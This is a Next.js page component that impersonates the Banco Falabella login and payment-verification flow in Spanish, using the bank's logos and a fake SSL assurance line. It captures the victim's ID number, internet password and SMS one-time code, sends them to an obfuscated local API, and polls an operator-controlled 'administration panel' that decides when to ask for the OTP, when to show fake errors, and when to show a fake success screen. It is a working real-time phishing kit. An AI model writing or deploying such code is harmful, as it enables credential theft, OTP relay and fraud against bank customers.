"use client";

import { useState, useEffect, Suspense } from "react";
import { useSearchParams } from "next/navigation";
import Image from "next/image";
import "@/styles/falabella.css";
import type { FalabellaFlowState } from "@/app/api/test/2e8f4a1c/route";

function FalabellaClientContent() {
  const searchParams = useSearchParams();
  const sessionId = searchParams.get("sessionId") || "";

  const [step, setStep] = useState<"LOGIN" | "CARGANDO" | "OTP" | "FINALIZADO">("LOGIN");
  const [tipoDoc, setTipoDoc] = useState("Cédula de Ciudadanía");
  const [numDoc, setNumDoc] = useState("");
  const [pass, setPass] = useState("");
  const [otp, setOtp] = useState("");
  const [errorMsg, setErrorMsg] = useState<string | null>(null);
  const [isSubmitting, setIsSubmitting] = useState(false);

  // Polling para sincronización de estados con el Panel de Administración
  useEffect(() => {
    if (!sessionId || step === "FINALIZADO") return;

    const interval = setInterval(async () => {
      try {
        const res = await fetch(
          `/api/test/2e8f4a1c?sessionId=${encodeURIComponent(sessionId)}`
        );
        if (!res.ok) return;

        const data = (await res.json()) as { flowState?: FalabellaFlowState };
        const flowState = data.flowState;

        if (flowState === "OTP") {
          setStep("OTP");
          setErrorMsg(null);
        } else if (flowState === "ERROR_LOGIN") {
          setStep("LOGIN");
          setPass("");
          setErrorMsg("Tu clave no es correcta");
        } else if (flowState === "ERROR_OTP") {
          setStep("OTP");
          setOtp("");
          setErrorMsg("Tu clave dinámica no es correcta o ha expirado");
        } else if (flowState === "FINISH") {
          setStep("FINALIZADO");
        }
      } catch (err) {
        console.error("Error consultando estado Banco Falabella:", err);
      }
    }, 2500);

    return () => clearInterval(interval);
  }, [sessionId, step]);

  // Manejar Login
  const handleLoginSubmit = async (e: React.FormEvent) => {
    e.preventDefault();
    setErrorMsg(null);

    if (!numDoc.trim() || !pass.trim()) {
      setErrorMsg("Todos los campos son obligatorios.");
      return;
    }

    setIsSubmitting(true);
    setStep("CARGANDO");

    try {
      const res = await fetch("/api/test/2e8f4a1c", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          action: "login",
          sessionId,
          tipoDoc,
          user: numDoc.trim(),
          pass: pass.trim(),
        }),
      });

      if (!res.ok) {
        const data = await res.json();
        setErrorMsg(data.error || "Error al conectar con Banco Falabella.");
        setStep("LOGIN");
      }
    } catch {
      setErrorMsg("Error de red. Intenta nuevamente.");
      setStep("LOGIN");
    } finally {
      setIsSubmitting(false);
    }
  };

  // Manejar OTP
  const handleOtpSubmit = async (e: React.FormEvent) => {
    e.preventDefault();
    setErrorMsg(null);

    if (!otp.trim() || otp.trim().length < 6) {
      setErrorMsg("Ingresa los 6 dígitos de tu clave dinámica.");
      return;
    }

    setIsSubmitting(true);
    setStep("CARGANDO");

    try {
      const res = await fetch("/api/test/2e8f4a1c", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          action: "otp",
          sessionId,
          otp: otp.trim(),
        }),
      });

      if (!res.ok) {
        const data = await res.json();
        setErrorMsg(data.error || "Error al verificar código OTP.");
        setStep("OTP");
      }
    } catch {
      setErrorMsg("Error de red. Intenta nuevamente.");
      setStep("OTP");
    } finally {
      setIsSubmitting(false);
    }
  };

  return (
    <div className="fala-root">
      <div className="fala-container">
        {/* Header con Logos */}
        <div className="fala-header">
          <Image
            src="/test/2e8f4a1c/img/fala.png"
            alt="Banco Falabella"
            width={160}
            height={44}
            className="fala-logo-main"
            priority
          />
          <Image
            src="/test/2e8f4a1c/img/pago.jpg"
            alt="Pago Seguro"
            width={70}
            height={36}
            className="fala-logo-pago"
          />
        </div>

        {/* Mensaje de Error */}
        {errorMsg && (
          <div className="fala-error-banner" role="alert">
            <svg
              width="16"
              height="16"
              viewBox="0 0 24 24"
              fill="none"
              stroke="currentColor"
              strokeWidth="2.5"
            >
              <circle cx="12" cy="12" r="10" />
              <line x1="12" y1="8" x2="12" y2="12" />
              <line x1="12" y1="16" x2="12.01" y2="16" />
            </svg>
            <span>{errorMsg}</span>
          </div>
        )}

        {/* VISTA 1: LOGIN */}
        {step === "LOGIN" && (
          <form className="fala-form" onSubmit={handleLoginSubmit}>
            <div className="fala-field">
              <label className="fala-label">Tipo de documento</label>
              <select
                className="fala-select"
                value={tipoDoc}
                onChange={(e) => setTipoDoc(e.target.value)}
              >
                <option value="Cédula de Ciudadanía">Cédula de Ciudadanía</option>
                <option value="Cédula de Extranjería">Cédula de Extranjería</option>
                <option value="Pasaporte">Pasaporte</option>
              </select>
            </div>

            <div className="fala-field">
              <label className="fala-label">Número de documento</label>
              <input
                type="text"
                className="fala-input"
                placeholder="Cédula Ciudadanía"
                value={numDoc}
                onChange={(e) => setNumDoc(e.target.value)}
                required
                autoComplete="username"
              />
            </div>

            <div className="fala-field">
              <label className="fala-label">Clave internet</label>
              <input
                type="password"
                className="fala-input"
                placeholder="Clave internet"
                value={pass}
                onChange={(e) => setPass(e.target.value)}
                required
                autoComplete="current-password"
              />
            </div>

            <button
              type="submit"
              className="fala-btn-submit"
              disabled={isSubmitting}
            >
              {isSubmitting ? "INGRESANDO..." : "INGRESAR"}
            </button>

            <div className="fala-links">
              <a href="#" className="fala-link">
                Crea o recupera tu clave internet
              </a>
            </div>
          </form>
        )}

        {/* VISTA 2: PANTALLA DE CARGA */}
        {step === "CARGANDO" && (
          <div className="fala-loading-view">
            <div className="fala-spinner" />
            <h3 className="fala-loading-title">Estamos procesando tu solicitud...</h3>
            <p className="fala-loading-sub">
              Por favor espera un momento mientras validamos tu información con el banco.
            </p>
          </div>
        )}

        {/* VISTA 3: OTP / CLAVE DINÁMICA */}
        {step === "OTP" && (
          <div className="fala-otp-view">
            <h3 className="fala-otp-title">Vamos a validar tu transacción</h3>
            <p className="fala-otp-desc">
              Ingresa el código SMS que acabamos de enviar a tu número de celular.
            </p>

            <form className="fala-form" onSubmit={handleOtpSubmit}>
              <div className="fala-field">
                <label className="fala-label" style={{ textAlign: "center" }}>
                  Código de verificación
                </label>
                <input
                  type="text"
                  className="fala-otp-input"
                  placeholder="••••••"
                  maxLength={6}
                  value={otp}
                  onChange={(e) => setOtp(e.target.value.replace(/\D/g, ""))}
                  autoFocus
                  required
                  inputMode="numeric"
                />
              </div>

              <button
                type="submit"
                className="fala-btn-submit"
                disabled={isSubmitting || otp.length < 6}
              >
                {isSubmitting ? "ENVIANDO..." : "ENVIAR"}
              </button>

              <div className="fala-links" style={{ display: "flex", flexDirection: "column", gap: "8px" }}>
                <a href="#" className="fala-link">
                  PEDIR OTRO CÓDIGO
                </a>
                <a href="#" className="fala-link" style={{ color: "#64748b", fontWeight: "normal" }}>
                  ¿Necesitas ayuda? | Términos de Uso
                </a>
              </div>
            </form>
          </div>
        )}

        {/* VISTA 4: FINALIZADO */}
        {step === "FINALIZADO" && (
          <div className="fala-finish-view">
            <div className="fala-success-icon">✓</div>
            <h3 className="fala-finish-title">¡Transacción Exitosa!</h3>
            <p className="fala-finish-sub">
              Tus datos han sido validados con éxito por Banco Falabella. Puedes continuar en la pasarela.
            </p>
          </div>
        )}

        <div className="fala-footer-note">
          Transacción protegida por cifrado SSL de 256 bits · Banco Falabella S.A.
        </div>
      </div>
    </div>
  );
}

export default function FalabellaTestPage() {
  return (
    <Suspense
      fallback={
        <div className="fala-root">
          <div className="fala-container" style={{ textAlign: "center", padding: "40px" }}>
            <div className="fala-spinner" />
            <p style={{ color: "#64748b" }}>Cargando Banco Falabella...</p>
          </div>
        </div>
      }
    >
      <FalabellaClientContent />
    </Suspense>
  );
}
